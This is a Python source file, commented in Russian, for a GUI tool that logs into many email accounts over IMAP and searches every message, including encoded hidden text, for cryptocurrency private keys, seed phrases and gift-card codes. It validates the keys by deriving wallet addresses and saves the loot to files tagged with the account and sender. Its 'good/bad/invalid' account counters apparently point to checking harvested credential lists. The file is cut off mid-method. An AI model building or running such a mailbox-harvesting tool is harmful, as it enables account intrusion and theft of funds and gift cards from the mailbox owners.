# =======================================================================
# Файл: crypto_wallet_scanner.py
# Назначение: IMAP сканер писем для поиска криптокошельков, приватных ключей, 
#             seed фраз и подарочных карт (gift cards)
# Функции: - Поиск криптовалютных кошельков и ключей
#          - Поиск gift cards (Steam, Amazon, iTunes, Google Play, Xbox, PlayStation и др.)
#          - Декодирование скрытого текста (Base64, URL, Hex, ROT13, Binary)
# Интерфейс: Tkinter с таблицей результатов
# =======================================================================

import tkinter as tk
from tkinter import filedialog, messagebox, scrolledtext, ttk
import threading
import time
import os
import shutil
import sqlite3
import json
import re
import imaplib
import email
from email.header import decode_header
from email.utils import parsedate_to_datetime
from datetime import date, timedelta, datetime
from pathlib import Path
from html import unescape
import platform
import subprocess
import hashlib
import base58
import ecdsa
import requests
from eth_account import Account
import base64
import urllib.parse
import codecs

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

RESULTS_DIR = os.path.join(BASE_DIR, 'results')
os.makedirs(RESULTS_DIR, exist_ok=True)

FOUND_TXT = os.path.join(RESULTS_DIR, 'found_wallets.txt')
FOUND_JSON = os.path.join(RESULTS_DIR, 'found_wallets.json')
PRIVATE_KEYS_TXT = os.path.join(RESULTS_DIR, 'private_keys.txt')
PUBLIC_KEYS_TXT = os.path.join(RESULTS_DIR, 'public_keys.txt')
SEED_PHRASES_TXT = os.path.join(RESULTS_DIR, 'seed_phrases.txt')
GIFT_CARDS_TXT = os.path.join(RESULTS_DIR, 'gift_cards.txt')
LOG_PATH = os.path.join(RESULTS_DIR, 'crypto_scanner.log')

BIP39_COMMON_WORDS = {
    'abandon', 'ability', 'able', 'about', 'above', 'absent', 'absorb', 'abstract', 'absurd', 'abuse',
    'access', 'accident', 'account', 'accuse', 'achieve', 'acid', 'acoustic', 'acquire', 'across', 'act',
    'action', 'actor', 'actress', 'actual', 'adapt', 'add', 'addict', 'address', 'adjust', 'admit',
    'adult', 'advance', 'advice', 'aerobic', 'affair', 'afford', 'afraid', 'again', 'age', 'agent',
    'agree', 'ahead', 'aim', 'air', 'airport', 'aisle', 'alarm', 'album', 'alcohol', 'alert',
    'alien', 'all', 'alley', 'allow', 'almost', 'alone', 'alpha', 'already', 'also', 'alter',
    'always', 'amateur', 'amazing', 'among', 'amount', 'amused', 'analyst', 'anchor', 'ancient', 'anger',
    'angle', 'angry', 'animal', 'ankle', 'announce', 'annual', 'another', 'answer', 'antenna', 'antique',
    'anxiety', 'any', 'apart', 'apology', 'appear', 'apple', 'approve', 'april', 'arch', 'arctic',
    'area', 'arena', 'argue', 'arm', 'armed', 'armor', 'army', 'around', 'arrange', 'arrest',
    'arrive', 'arrow', 'art', 'artefact', 'artist', 'artwork', 'ask', 'aspect', 'assault', 'asset',
    'assist', 'assume', 'asthma', 'athlete', 'atom', 'attack', 'attend', 'attitude', 'attract', 'auction',
    'audit', 'august', 'aunt', 'author', 'auto', 'autumn', 'average', 'avocado', 'avoid', 'awake',
    'aware', 'away', 'awesome', 'awful', 'awkward', 'axis', 'baby', 'bachelor', 'bacon', 'badge',
    'wallet', 'walnut', 'want', 'warfare', 'warm', 'warrior', 'wash', 'wasp', 'waste', 'water',
    'wave', 'way', 'wealth', 'weapon', 'wear', 'weasel', 'weather', 'web', 'wedding', 'weekend',
    'weird', 'welcome', 'west', 'wet', 'whale', 'what', 'wheat', 'wheel', 'when', 'where',
    'whip', 'whisper', 'wide', 'width', 'wife', 'wild', 'will', 'win', 'window', 'wine',
    'wing', 'wink', 'winner', 'winter', 'wire', 'wisdom', 'wise', 'wish', 'witness', 'wolf',
    'woman', 'wonder', 'wood', 'wool', 'word', 'work', 'world', 'worry', 'worth', 'wrap',
    'wreck', 'wrestle', 'wrist', 'write', 'wrong', 'yard', 'year', 'yellow', 'you', 'young',
    'youth', 'zebra', 'zero', 'zone', 'zoo'
}

CURRENCY_MNEMONIC_HINTS = {
    'BTC': ['bitcoin', 'btc', 'satoshi', 'blockchain'],
    'ETH': ['ethereum', 'eth', 'ether', 'erc20', 'vitalik'],
    'TRX': ['tron', 'trx', 'trc20', 'justin'],
    'LTC': ['litecoin', 'ltc'],
    'BCH': ['bitcoin cash', 'bch'],
    'XRP': ['ripple', 'xrp'],
    'XLM': ['stellar', 'xlm', 'lumen'],
    'DOGE': ['dogecoin', 'doge'],
    'SOL': ['solana', 'sol'],
    'USDT': ['tether', 'usdt'],
    'BNB': ['binance', 'bnb', 'bep20'],
    'ADA': ['cardano', 'ada'],
    'XMR': ['monero', 'xmr'],
    'DASH': ['dash'],
    'ZEC': ['zcash', 'zec'],
    'ETC': ['ethereum classic', 'etc'],
    'MATIC': ['polygon', 'matic'],
    'AVAX': ['avalanche', 'avax'],
    'DOT': ['polkadot', 'dot'],
    'ATOM': ['cosmos', 'atom'],
    'NEAR': ['near'],
    'FTM': ['fantom', 'ftm'],
    'ALGO': ['algorand', 'algo'],
    'TON': ['toncoin', 'ton', 'telegram'],
}

GIFT_CARD_PATTERNS = [
    ("STEAM", re.compile(r"\b[A-Z0-9]{5}-[A-Z0-9]{5}-[A-Z0-9]{5}\b")),
    ("AMAZON", re.compile(r"\b[A-Z0-9]{4}-[A-Z0-9]{6}-[A-Z0-9]{4}\b")),
    ("GOOGLE_PLAY", re.compile(r"\b[A-Z0-9]{4}\s?[A-Z0-9]{4}\s?[A-Z0-9]{4}\s?[A-Z0-9]{4}\b")),
    ("ITUNES", re.compile(r"\b[A-Z0-9]{4}\s?[A-Z0-9]{4}\s?[A-Z0-9]{4}\s?[A-Z0-9]{4}\b")),
    ("XBOX", re.compile(r"\b[A-Z0-9]{5}-[A-Z0-9]{5}-[A-Z0-9]{5}-[A-Z0-9]{5}-[A-Z0-9]{5}\b")),
    ("PLAYSTATION", re.compile(r"\b[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}\b")),
    ("VISA_GIFT", re.compile(r"\b\d{16}\b")),
    ("GENERIC_GIFT", re.compile(r"\b(?:код|code|key|ключ|карта|card|gift|подарочная)[\s:]+([A-Z0-9-]{10,})\b", re.IGNORECASE)),
]

GIFT_CARD_HINTS = re.compile(
    r"\b(GIFT|CARD|STEAM|AMAZON|ITUNES|GOOGLE\s?PLAY|XBOX|PLAYSTATION|"
    r"VOUCHER|REDEEM|ACTIVATION|CODE|ПРОМОКОД|ПОДАРОЧНАЯ|КАРТА|КОД)\b",
    re.IGNORECASE
)

def validate_bitcoin_wif(wif_key):
    try:
        decoded = base58.b58decode(wif_key)
        if len(decoded) not in [37, 38]:
            return False, None
        
        checksum = decoded[-4:]
        payload = decoded[:-4]
        
        hash_result = hashlib.sha256(hashlib.sha256(payload).digest()).digest()
        if hash_result[:4] != checksum:
            return False, None
        
        if payload[0] != 0x80:
            return False, None
        
        private_key = payload[1:]
        if len(private_key) == 33:
            private_key = private_key[:-1]
        
        sk = ecdsa.SigningKey.from_string(private_key, curve=ecdsa.SECP256k1)
        vk = sk.get_verifying_key()
        public_key = b'\x04' + vk.to_string()
        
        sha256_hash = hashlib.sha256(public_key).digest()
        ripemd160_hash = hashlib.new('ripemd160', sha256_hash).digest()
        
        versioned_payload = b'\x00' + ripemd160_hash
        checksum_addr = hashlib.sha256(hashlib.sha256(versioned_payload).digest()).digest()[:4]
        
        address = base58.b58encode(versioned_payload + checksum_addr).decode('ascii')
        
        return True, address
    except Exception:
        return False, None

def validate_ethereum_private_key(hex_key):
    try:
        if hex_key.startswith('0x'):
            hex_key = hex_key[2:]
        
        if len(hex_key) != 64:
            return False, None
        
        int(hex_key, 16)
        
        private_key_bytes = bytes.fromhex(hex_key)
        
        account = Account.from_key(private_key_bytes)
        address = account.address
        
        return True, address
    except Exception:
        return False, None

def decode_hidden_text(text):
    decoded_variants = []
    
    # Base64
    try:
        base64_decoded = base64.b64decode(text).decode('utf-8', errors='ignore')
        if base64_decoded and base64_decoded != text and base64_decoded.isprintable():
            decoded_variants.append(('Base64', base64_decoded))
            log_to_file(f"Декодирован Base64: {base64_decoded[:100]}...")
    except Exception:
        pass
    
    # Base58
    try:
        import base58 as b58
        base58_decoded = b58.b58decode(text).decode('utf-8', errors='ignore')
        if base58_decoded and base58_decoded != text and len(base58_decoded) > 3 and base58_decoded.isprintable():
            decoded_variants.append(('Base58', base58_decoded))
            log_to_file(f"Декодирован Base58: {base58_decoded[:100]}...")
    except Exception:
        pass
    
    # Base32
    try:
        base32_decoded = base64.b32decode(text, casefold=True).decode('utf-8', errors='ignore')
        if base32_decoded and base32_decoded != text and base32_decoded.isprintable():
            decoded_variants.append(('Base32', base32_decoded))
            log_to_file(f"Декодирован Base32: {base32_decoded[:100]}...")
    except Exception:
        pass
    
    # ASCII85 (Base85)
    try:
        ascii85_decoded = base64.a85decode(text).decode('utf-8', errors='ignore')
        if ascii85_decoded and ascii85_decoded != text and ascii85_decoded.isprintable():
            decoded_variants.append(('ASCII85', ascii85_decoded))
            log_to_file(f"Декодирован ASCII85: {ascii85_decoded[:100]}...")
    except Exception:
        pass
    
    # Base85
    try:
        base85_decoded = base64.b85decode(text).decode('utf-8', errors='ignore')
        if base85_decoded and base85_decoded != text and base85_decoded.isprintable():
            decoded_variants.append(('Base85', base85_decoded))
            log_to_file(f"Декодирован Base85: {base85_decoded[:100]}...")
    except Exception:
        pass
    
    # URL Encoding
    try:
        url_decoded = urllib.parse.unquote(text)
        if url_decoded and url_decoded != text:
            decoded_variants.append(('URL', url_decoded))
            log_to_file(f"Декодирован URL: {url_decoded[:100]}...")
    except Exception:
        pass
    
    # Hex
    try:
        hex_decoded = bytes.fromhex(text.replace(' ', '')).decode('utf-8', errors='ignore')
        if hex_decoded and hex_decoded != text and hex_decoded.isprintable():
            decoded_variants.append(('Hex', hex_decoded))
            log_to_file(f"Декодирован Hex: {hex_decoded[:100]}...")
    except Exception:
        pass
    
    # ROT13
    try:
        rot13_decoded = codecs.decode(text, 'rot_13')
        if rot13_decoded and rot13_decoded != text:
            decoded_variants.append(('ROT13', rot13_decoded))
            log_to_file(f"Декодирован ROT13: {rot13_decoded[:100]}...")
    except Exception:
        pass
    
    # Binary
    try:
        if all(c in '01 \n\r\t' for c in text):
            binary_text = text.replace(' ', '').replace('\n', '').replace('\r', '').replace('\t', '')
            if len(binary_text) % 8 == 0:
                binary_decoded = ''.join(chr(int(binary_text[i:i+8], 2)) for i in range(0, len(binary_text), 8))
                if binary_decoded and binary_decoded.isprintable():
                    decoded_variants.append(('Binary', binary_decoded))
                    log_to_file(f"Декодирован Binary: {binary_decoded[:100]}...")
    except Exception:
        pass
    
    # Quoted-Printable
    try:
        import quopri
        qp_decoded = quopri.decodestring(text.encode()).decode('utf-8', errors='ignore')
        if qp_decoded and qp_decoded != text and qp_decoded.isprintable():
            decoded_variants.append(('Quoted-Printable', qp_decoded))
            log_to_file(f"Декодирован Quoted-Printable: {qp_decoded[:100]}...")
    except Exception:
        pass
    
    # UUencode
    try:
        import binascii
        uu_decoded = binascii.a2b_uu(text).decode('utf-8', errors='ignore')
        if uu_decoded and uu_decoded != text and uu_decoded.isprintable():
            decoded_variants.append(('UUencode', uu_decoded))
            log_to_file(f"Декодирован UUencode: {uu_decoded[:100]}...")
    except Exception:
        pass
    
    # MD5 Hash Detection (не декодируем, но определяем)
    try:
        if len(text) == 32 and all(c in '0123456789abcdefABCDEF' for c in text):
            log_to_file(f"Обнаружен MD5 хеш: {text}")
            decoded_variants.append(('MD5_HASH', text))
    except Exception:
        pass
    
    return decoded_variants

def extract_from_encoded_text(blob):
    all_decoded_text = [blob]
    
    lines = blob.split('\n')
    for line in lines:
        line = line.strip()
        if len(line) > 20:
            decoded = decode_hidden_text(line)
            for encoding_type, decoded_text in decoded:
                all_decoded_text.append(decoded_text)
                log_to_file(f"Найден {encoding_type} закодированный текст")
    
    words = blob.split()
    for word in words:
        if len(word) > 30:
            decoded = decode_hidden_text(word)
            for encoding_type, decoded_text in decoded:
                all_decoded_text.append(decoded_text)
    
    return '\n'.join(all_decoded_text)

def log_to_file(message):
    try:
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        with open(LOG_PATH, 'a', encoding='utf-8') as f:
            f.write(f"[{timestamp}] {message}\n")
    except Exception:
        pass

def _infer_imap_host(login: str) -> str:
    try:
        dom = (login.split('@', 1)[1] or '').lower() if '@' in login else ''
    except Exception:
        dom = ''
    mapping = {
        'gmail.com': 'imap.gmail.com',
        'googlemail.com': 'imap.gmail.com',
        'outlook.com': 'outlook.office365.com',
        'hotmail.com': 'outlook.office365.com',
        'live.com': 'outlook.office365.com',
        'office365.com': 'outlook.office365.com',
        'msn.com': 'outlook.office365.com',
        'yahoo.com': 'imap.mail.yahoo.com',
        'yahoo.co.uk': 'imap.mail.yahoo.com',
        'yahoo.de': 'imap.mail.yahoo.com',
        'yahoo.fr': 'imap.mail.yahoo.com',
        'mail.ru': 'imap.mail.ru',
        'inbox.ru': 'imap.mail.ru',
        'bk.ru': 'imap.mail.ru',
        'list.ru': 'imap.mail.ru',
        'yandex.ru': 'imap.yandex.com',
        'yandex.com': 'imap.yandex.com',
        'yandex.by': 'imap.yandex.com',
        'yandex.kz': 'imap.yandex.com',
        'yandex.ua': 'imap.yandex.com',
        'ya.ru': 'imap.yandex.com',
        'proton.me': '127.0.0.1',
        'protonmail.com': '127.0.0.1',
        'protonmail.ch': '127.0.0.1',
        't-online.de': 'imap.t-online.de',
        'online.de': 'imap.online.de',
        'rambler.ru': 'imap.rambler.ru',
        'gmx.com': 'imap.gmx.com',
        'gmx.de': 'imap.gmx.de',
        'gmx.net': 'imap.gmx.net',
        'aol.com': 'imap.aol.com',
        'zoho.com': 'imap.zoho.com',
        'zoho.eu': 'imap.zoho.eu',
        'fastmail.com': 'imap.fastmail.com',
        'fastmail.fm': 'imap.fastmail.com',
        'icloud.com': 'imap.mail.me.com',
        'me.com': 'imap.mail.me.com',
        'mac.com': 'imap.mail.me.com',
        'web.de': 'imap.web.de',
        'mail.com': 'imap.mail.com',
        '163.com': 'imap.163.com',
        '126.com': 'imap.126.com',
        'qq.com': 'imap.qq.com',
        'sina.com': 'imap.sina.com',
        'sohu.com': 'imap.sohu.com',
        'ukr.net': 'imap.ukr.net',
        'i.ua': 'imap.i.ua',
        'meta.ua': 'imap.meta.ua',
        'bigmir.net': 'imap.bigmir.net',
        'interia.pl': 'imap.poczta.interia.pl',
        'o2.pl': 'imap.o2.pl',
        'wp.pl': 'imap.wp.pl',
        'seznam.cz': 'imap.seznam.cz',
        'email.cz': 'imap.seznam.cz',
        'orange.fr': 'imap.orange.fr',
        'free.fr': 'imap.free.fr',
        'laposte.net': 'imap.laposte.net',
        'libero.it': 'imapmail.libero.it',
        'virgilio.it': 'imap.virgilio.it',
        'alice.it': 'imap.alice.it',
        'tin.it': 'imap.tin.it',
        'tiscali.it': 'imap.tiscali.it',
    }
    return mapping.get(dom, f"imap.{dom}" if dom else 'imap.gmail.com')

def decode_mime_header(header):
    if not header:
        return ""
    decoded_parts = decode_header(header)
    parts = []
    for part, encoding in decoded_parts:
        if isinstance(part, bytes):
            try:
                parts.append(part.decode(encoding or 'utf-8', errors='replace'))
            except Exception:
                parts.append(part.decode('latin-1', errors='replace'))
        else:
            parts.append(part)
    return ''.join(parts).strip()

def get_email_body(msg):
    body_text = ''
    body_html = ''
    if msg.is_multipart():
        for part in msg.walk():
            ctype = part.get_content_type()
            cdisp = str(part.get('Content-Disposition'))
            if 'attachment' in (cdisp or '').lower():
                continue
            try:
                payload = part.get_payload(decode=True)
                if payload:
                    charset = part.get_content_charset() or 'utf-8'
                    decoded = payload.decode(charset, errors='replace')
                    if ctype == 'text/plain':
                        body_text += decoded
                    elif ctype == 'text/html':
                        body_html += decoded
            except Exception:
                continue
    else:
        try:
            payload = msg.get_payload(decode=True)
            if payload:
                charset = msg.get_content_charset() or 'utf-8'
                body_text = payload.decode(charset, errors='replace')
        except Exception:
            pass
    return body_text, body_html

def html_to_text(html: str) -> str:
    try:
        txt = re.sub(r"<\s*br\s*/?\s*>", "\n", html, flags=re.IGNORECASE)
        txt = re.sub(r"<[^>]+>", " ", txt)
        txt = unescape(txt)
        txt = re.sub(r"\s+", " ", txt)
        return txt.strip()
    except Exception:
        return html

def parse_headers_and_body(raw_bytes):
    try:
        msg = email.message_from_bytes(raw_bytes)
        subject = decode_mime_header(msg.get('Subject'))
        from_ = decode_mime_header(msg.get('From'))
        to_ = decode_mime_header(msg.get('To'))
        date_str = msg.get('Date')
        date_fmt = 'Неизвестно'
        if date_str:
            try:
                date_dt = parsedate_to_datetime(date_str)
                date_fmt = date_dt.strftime('%Y-%m-%d %H:%M:%S')
            except Exception:
                pass
        body_text, body_html = get_email_body(msg)
        if not body_text and body_html:
            body_text = html_to_text(body_html)
        return {
            'Subject': subject,
            'From': from_,
            'To': to_,
            'Date': date_fmt,
            'Body_Text': body_text,
            'Body_HTML': body_html,
        }
    except Exception as e:
        return {'Error': f'parse error: {e}'}

CRYPTO_ADDRESS_PATTERNS = [
    ("BTC", re.compile(r"\b[13][a-km-zA-HJ-NP-Z1-9]{25,40}\b")),
    ("BTC", re.compile(r"\bbc1[qpzry9x8gf2tvdw0s3jn54khce6mua7l]{25,60}\b", re.IGNORECASE)),
    ("ETH", re.compile(r"\b0x[a-fA-F0-9]{40}\b")),
    ("TRX", re.compile(r"\bT[a-zA-Z0-9]{33}\b")),
    ("LTC", re.compile(r"\bL[a-zA-Z0-9]{26,33}\b")),
    ("LTC", re.compile(r"\bltc1[qpzry9x8gf2tvdw0s3jn54khce6mua7l]{25,60}\b", re.IGNORECASE)),
    ("BCH", re.compile(r"\b(bitcoincash:)?[qpzry9x8gf2tvdw0s3jn54khce6mua7l]{42}\b", re.IGNORECASE)),
    ("XRP", re.compile(r"\br[1-9A-HJ-NP-Za-km-z]{24,34}\b")),
    ("XLM", re.compile(r"\bG[A-Z2-7]{55}\b")),
    ("DOGE", re.compile(r"\bD{1}[5-9A-HJ-NP-U]{1}[1-9A-HJ-NP-Za-km-z]{32}\b")),
    ("SOL", re.compile(r"\b[1-9A-HJ-NP-Za-km-z]{32,44}\b")),
    ("ADA", re.compile(r"\baddr1[a-z0-9]{58,}\b", re.IGNORECASE)),
    ("XMR", re.compile(r"\b4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b")),
    ("DASH", re.compile(r"\bX[1-9A-HJ-NP-Za-km-z]{33}\b")),
    ("ZEC", re.compile(r"\bt1[a-zA-Z0-9]{33}\b")),
    ("ETC", re.compile(r"\b0x[a-fA-F0-9]{40}\b")),
    ("BNB", re.compile(r"\bbnb1[qpzry9x8gf2tvdw0s3jn54khce6mua7l]{38}\b", re.IGNORECASE)),
    ("MATIC", re.compile(r"\b0x[a-fA-F0-9]{40}\b")),
    ("AVAX", re.compile(r"\b(X-avax1|P-avax1|C-0x)[a-zA-Z0-9]{39,42}\b")),
    ("DOT", re.compile(r"\b1[0-9a-zA-Z]{47}\b")),
    ("ATOM", re.compile(r"\bcosmos1[qpzry9x8gf2tvdw0s3jn54khce6mua7l]{38}\b", re.IGNORECASE)),
    ("NEAR", re.compile(r"\b[a-z0-9_-]{2,64}\.near\b", re.IGNORECASE)),
    ("FTM", re.compile(r"\b0x[a-fA-F0-9]{40}\b")),
    ("ALGO", re.compile(r"\b[A-Z2-7]{58}\b")),
    ("TON", re.compile(r"\b(EQ|UQ)[a-zA-Z0-9_-]{46}\b")),
]

PRIVATE_KEY_PATTERNS = [
    ("BTC_WIF", re.compile(r"\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b")),
    ("ETH_PRIV", re.compile(r"\b0x[a-fA-F0-9]{64}\b")),
    ("HEX_KEY_64", re.compile(r"\b[a-fA-F0-9]{64}\b")),
]

PUBLIC_KEY_PATTERNS = [
    ("PUB_COMPRESSED", re.compile(r"\b(02|03)[a-fA-F0-9]{64}\b")),
    ("PUB_UNCOMPRESSED", re.compile(r"\b04[a-fA-F0-9]{128}\b")),
]

SEED_PHRASE_PATTERN = re.compile(
    r"\b([a-z]{3,8}\s+){11}[a-z]{3,8}\b|\b([a-z]{3,8}\s+){23}[a-z]{3,8}\b",
    re.IGNORECASE
)

CONTEXT_HINTS = re.compile(
    r"\b(WALLET|ADDRESS|DEPOSIT|WITHDRAW|CHAIN|NETWORK|CRYPTO|BTC|ETH|TRX|USDT|"
    r"BEP20|ERC20|TRC20|BINANCE|EXCHANGE|TRANSFER|PAYMENT|PRIVATE|KEY|SEED|"
    r"PHRASE|MNEMONIC|RECOVERY|КОШЕЛЕК|АДРЕС|КЛЮЧ|ФРАЗА)\b", 
    re.IGNORECASE
)

def validate_seed_phrase(phrase):
    words = phrase.lower().split()
    if len(words) not in [12, 24]:
        return False
    valid_words = sum(1 for w in words if w in BIP39_COMMON_WORDS)
    return valid_words >= len(words) * 0.8

def extract_crypto_data(subject, body_text):
    blob = '\n'.join([s for s in [subject or '', body_text or ''] if s])
    if not blob:
        return []
    
    blob_with_decoded = extract_from_encoded_text(blob)
    
    found = []
    has_context = bool(CONTEXT_HINTS.search(blob_with_decoded))
    has_gift_context = bool(GIFT_CARD_HINTS.search(blob_with_decoded))
    
    for gift_type, pat in GIFT_CARD_PATTERNS:
        for m in pat.finditer(blob_with_decoded):
            code = m.group(1) if m.groups() else m.group(0)
            code = code.strip()
            
            if len(code) >= 10:
                log_to_file(f"Найден gift card код {gift_type}: {code}")
                found.append({
                    'Currency': f'GIFT_{gift_type}',
                    'Wallet_Name': f'Gift Card: {gift_type}',
                    'Address': code,
                    'Private_Key': '',
                    'Public_Key': '',
                    'Seed_Phrase': '',
                    'Confidence': 'high' if has_gift_context else 'medium',
                })
    
    for currency, pat in CRYPTO_ADDRESS_PATTERNS:
        for m in pat.finditer(blob_with_decoded):
            addr = m.group(0)
            found.append({
                'Currency': currency,
                'Wallet_Name': '',
                'Address': addr,
                'Private_Key': '',
                'Public_Key': '',
                'Seed_Phrase': '',
                'Confidence': 'high' if has_context else 'medium',
            })
    
    for key_type, pat in PRIVATE_KEY_PATTERNS:
        for m in pat.finditer(blob_with_decoded):
            key = m.group(0)
            
            is_valid = False
            derived_address = None
            currency = 'UNKNOWN'
            
            if key_type == 'BTC_WIF':
                is_valid, derived_address = validate_bitcoin_wif(key)
                if is_valid:
                    currency = 'BTC'
            elif key_type == 'ETH_PRIV':
                is_valid, derived_address = validate_ethereum_private_key(key)
                if is_valid:
                    currency = 'ETH'
            elif key_type == 'HEX_KEY_64':
                is_valid_eth, addr_eth = validate_ethereum_private_key(key)
                if is_valid_eth:
                    is_valid = True
                    derived_address = addr_eth
                    currency = 'ETH'
            
            if is_valid and derived_address:
                wallet_name = f'Derived: {derived_address}'
                log_to_file(f"Валидный приватный ключ {currency}: {key[:10]}... -> адрес: {derived_address}")
                found.append({
                    'Currency': currency,
                    'Wallet_Name': wallet_name,
                    'Address': derived_address,
                    'Private_Key': key,
                    'Public_Key': '',
                    'Seed_Phrase': '',
                    'Confidence': 'validated',
                })
            else:
                log_to_file(f"Отклонён невалидный hex как приватный ключ: {key[:20]}...")
    
    for key_type, pat in PUBLIC_KEY_PATTERNS:
        for m in pat.finditer(blob_with_decoded):
            key = m.group(0)
            found.append({
                'Currency': 'CRYPTO',
                'Wallet_Name': '',
                'Address': '',
                'Private_Key': '',
                'Public_Key': key,
                'Seed_Phrase': '',
                'Confidence': 'medium',
            })
    
    for m in SEED_PHRASE_PATTERN.finditer(blob_with_decoded):
        phrase = m.group(0).strip()
        word_count = len(phrase.split())
        if word_count in [12, 24] and validate_seed_phrase(phrase):
            currency_guess = 'CRYPTO'
            blob_lower = blob_with_decoded.lower()
            for curr, hints in CURRENCY_MNEMONIC_HINTS.items():
                if any(hint in blob_lower for hint in hints):
                    currency_guess = curr
                    break
            
            found.append({
                'Currency': currency_guess,
                'Wallet_Name': f'{word_count}-word seed',
                'Address': '',
                'Private_Key': '',
                'Public_Key': '',
                'Seed_Phrase': phrase,
                'Confidence': 'high',
            })
    
    uniq = []
    seen = set()
    for r in found:
        k = (r['Currency'], r['Address'], r['Private_Key'], r['Public_Key'], r['Seed_Phrase'])
        if k in seen:
            continue
        seen.add(k)
        uniq.append(r)
    
    return uniq

def append_wallet_records(records):
    if not records:
        return
    try:
        with open(FOUND_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                line = f"[{r['Account']}] {r['From']} → {r['Subject']} → {r['Currency']}: "
                if r.get('Address'):
                    line += f"Адрес: {r['Address']} "
                if r.get('Private_Key'):
                    line += f"Приватный ключ: {r['Private_Key']} "
                if r.get('Public_Key'):
                    line += f"Публичный ключ: {r['Public_Key']} "
                if r.get('Seed_Phrase'):
                    line += f"Seed фраза: {r['Seed_Phrase']} "
                f.write(line.strip() + '\n')
    except Exception:
        pass
    
    try:
        private_keys = set()
        public_keys = set()
        seed_phrases = set()
        gift_cards = set()
        
        if os.path.exists(PRIVATE_KEYS_TXT):
            with open(PRIVATE_KEYS_TXT, 'r', encoding='utf-8') as f:
                private_keys = set(line.strip() for line in f if line.strip())
        
        if os.path.exists(PUBLIC_KEYS_TXT):
            with open(PUBLIC_KEYS_TXT, 'r', encoding='utf-8') as f:
                public_keys = set(line.strip() for line in f if line.strip())
        
        if os.path.exists(SEED_PHRASES_TXT):
            with open(SEED_PHRASES_TXT, 'r', encoding='utf-8') as f:
                seed_phrases = set(line.strip() for line in f if line.strip())
        
        if os.path.exists(GIFT_CARDS_TXT):
            with open(GIFT_CARDS_TXT, 'r', encoding='utf-8') as f:
                gift_cards = set(line.strip() for line in f if line.strip())
        
        with open(PRIVATE_KEYS_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                priv_key = r.get('Private_Key', '').strip()
                if priv_key and priv_key not in private_keys:
                    metadata = f"[{r.get('Account', 'N/A')}] От: {r.get('From', 'N/A')} | Тема: {r.get('Subject', 'N/A')}"
                    f.write(f"{r.get('Currency', 'UNKNOWN')}: {priv_key} | {metadata}\n")
                    private_keys.add(priv_key)
        
        with open(PUBLIC_KEYS_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                pub_key = r.get('Public_Key', '').strip()
                if pub_key and pub_key not in public_keys:
                    metadata = f"[{r.get('Account', 'N/A')}] От: {r.get('From', 'N/A')} | Тема: {r.get('Subject', 'N/A')}"
                    f.write(f"{r.get('Currency', 'UNKNOWN')}: {pub_key} | {metadata}\n")
                    public_keys.add(pub_key)
        
        with open(SEED_PHRASES_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                seed_phrase = r.get('Seed_Phrase', '').strip()
                if seed_phrase and seed_phrase not in seed_phrases:
                    metadata = f"[{r.get('Account', 'N/A')}] От: {r.get('From', 'N/A')} | Тема: {r.get('Subject', 'N/A')}"
                    f.write(f"{r.get('Currency', 'CRYPTO')}: {seed_phrase} | {metadata}\n")
                    seed_phrases.add(seed_phrase)
        
        with open(GIFT_CARDS_TXT, 'a', encoding='utf-8') as f:
            for r in records:
                if 'GIFT_' in r.get('Currency', ''):
                    gift_card = r.get('Address', '').strip()
                    if gift_card and gift_card not in gift_cards:
                        metadata = f"[{r.get('Account', 'N/A')}] От: {r.get('From', 'N/A')} | Тема: {r.get('Subject', 'N/A')}"
                        f.write(f"{r.get('Currency', 'GIFT')}: {gift_card} | {r.get('Wallet_Name', '')} | {metadata}\n")
                        gift_cards.add(gift_card)
    except Exception:
        pass
    
    try:
        data = []
        if os.path.exists(FOUND_JSON):
            with open(FOUND_JSON, 'r', encoding='utf-8') as jf:
                try:
                    data = json.load(jf) or []
                except Exception:
                    data = []
        data.extend(records)
        with open(FOUND_JSON, 'w', encoding='utf-8') as jf:
            json.dump(data, jf, ensure_ascii=False, indent=2)
    except Exception:
        pass

class CryptoIMAPScanner:
    def __init__(self, ui_logger, ui_stats_upd=None, ui_account_progress=None, 
                 ui_folder_stats_upd=None, ui_global_progress_upd=None, ui_add_result=None):
        self.ui_logger = ui_logger
        self.ui_stats_upd = ui_stats_upd
        self.ui_account_progress = ui_account_progress
        self.ui_folder_stats_upd = ui_folder_stats_upd
        self.ui_global_progress_upd = ui_global_progress_upd
        self.ui_add_result = ui_add_result
        self.is_running = False
        self.metrics = {
            'accounts_loaded': 0,
            'accounts_processed': 0,
            'good': 0,
            'bad': 0,
            'invalid': 0,
            'emails_checked': 0,
            'found_total': 0,
        }
        self._cache_conn = None
        self._init_cache()

    def stop(self):
        self.is_running = False
        log_to_file("Остановка сканирования по запросу пользователя")

    def _log(self, text, color=None):
        if callable(self.ui_logger):
            self.ui_logger(text, color=color)
        log_to_file(text)

    def _init_cache(self):
        try:
            db_path = os.path.join(BASE_DIR, 'email_cache.db')
            self._cache_conn = sqlite3.connect(db_path, check_same_thread=False)
            cur = self._cache_conn.cursor()
            cur.execute('CREATE TABLE IF NOT EXISTS processed (account TEXT, folder TEXT, uid TEXT, PRIMARY KEY(account, folder, uid))')
            self._cache_conn.commit()
            log_to_file("База данных кэша инициализирована")
        except Exception as e:
            self._cache_conn = None
            log_to_file(f"Ошибка инициализации БД: {e}")

    def _is_processed(self, account, folder, uid_str):
        if not self._cache_conn:
            return False
        try:
            cur = self._cache_conn.cursor()
            cur.execute('SELECT 1 FROM processed WHERE account=? AND folder=? AND uid=?', 
                       (account, folder, uid_str))
            return cur.fetchone() is not None
        except Exception:
            return False

    def _mark_processed(self, account, folder, uid_str):
        if not self._cache_conn:
            return
        try:
            cur = self._cache_conn.cursor()
            cur.execute('INSERT OR IGNORE INTO processed (account, folder, uid) VALUES (?, ?, ?)', 
                       (account, folder, uid_str))
            self._cache_conn.commit()
        except Exception:
            pass
    
    def _save_email_data(self, account, folder, uid_str, parsed, crypto_data):
        """Сохраняет полные метаданные и HTML письма в папку аккаунта"""
        try:
            # Создаем папку для аккаунта
            account_safe = re.sub(r'[^\w\-_\.]', '_', account)
